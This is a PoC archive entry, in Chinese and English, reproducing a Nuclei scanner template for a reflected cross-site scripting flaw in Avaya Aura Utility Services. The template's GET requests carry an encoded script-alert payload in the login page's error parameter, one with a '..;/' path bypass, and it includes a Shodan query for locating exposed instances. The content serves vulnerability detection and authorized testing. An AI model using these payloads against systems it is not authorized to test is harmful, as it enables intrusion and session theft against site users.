---
title: 'avaya-aura-xss: Avaya Aura Utility Services Administration - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: avaya
product: avaya-aura-xss
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/avaya/avaya-aura-xss.yaml
biupoc_url: https://poc.biu.life/ti/UKTUqcfYxl0m5qu-VT9CSnSER-x6UHN3T68wO2nmABDBrlgyRrS-g9_AGFsYVsUqzNlbK_uJue0W_myMitIwCFKjbQBJaXY404ksMY6vmWxIWpSSDYZGJn7PZ4YkvX7a
references:
- https://s4e.io/tools/avaya-aura-xss
- https://www.assetnote.io/resources/research/rce-in-avaya-aura-device-services
- https://www.deepwatch.com/labs/customer-advisory-awareness-deepwatch-observes-unauthenticated-remote-code-execution-vulnerability-exploitation-in-avaya-aura-device-services/
- https://nvd.nist.gov/vuln/detail/CVE-2021-25656
- https://www.cvedetails.com/version/815175/Avaya-Aura-Utility-Services-7.0.1.2.html
---

# avaya-aura-xss: Avaya Aura Utility Services Administration - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/UKTUqcfYxl0m5qu-VT9CSnSER-x6UHN3T68wO2nmABDBrlgyRrS-g9_AGFsYVsUqzNlbK_uJue0W_myMitIwCFKjbQBJaXY404ksMY6vmWxIWpSSDYZGJn7PZ4YkvX7a) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：avaya-aura-xss
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Avaya Aura Utility Services Administration contains a cross-site scripting vulnerability. An attacker can inject arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: avaya-aura-xss

info:
  name: Avaya Aura Utility Services Administration - Cross-Site Scripting
  author: DhiyaneshDk
  severity: medium
  description: Avaya Aura Utility Services Administration contains a cross-site scripting vulnerability. An attacker can inject arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.
  reference:
    - https://blog.assetnote.io/2023/02/01/rce-in-avaya-aura/
    - https://download.avaya.com/css/public/documents/101076366
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-80
    cpe: cpe:2.3:a:avaya:aura_utility_services:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 2
    shodan-query: html:"Avaya Aura"
    product: aura_utility_services
    vendor: avaya
  tags: xss,avaya,aura,iot,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/admin/public/login.jsp?error=%3Cscript%3Ealert(document.domain)%3C/script%3e"
      - "{{BaseURL}}/acs/..;/admin/public/login.jsp?error=%3Cscript%3Ealert(document.domain)%3C/script%3e"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '<script>alert(document.domain)</script>'
          - 'Avaya Aura Device Services'
        condition: and

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502206d62b4c6d63ca30de9cf9969756fec5f584368b92d441cc58b5e20337e41fcf80221009a3b6367fa013d6227ccf69aaccb2a3ce1240bc49e9588cb390c2561067d72a2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_avaya-aura-xss-avaya-aura-utility-services-administration-cross-site-scripting.yaml`](../../pocs/2025/2025_avaya-aura-xss-avaya-aura-utility-services-administration-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/avaya/avaya-aura-xss.yaml
- https://s4e.io/tools/avaya-aura-xss
- https://www.assetnote.io/resources/research/rce-in-avaya-aura-device-services
- https://www.deepwatch.com/labs/customer-advisory-awareness-deepwatch-observes-unauthenticated-remote-code-execution-vulnerability-exploitation-in-avaya-aura-device-services/
- https://nvd.nist.gov/vuln/detail/CVE-2021-25656
- https://www.cvedetails.com/version/815175/Avaya-Aura-Utility-Services-7.0.1.2.html
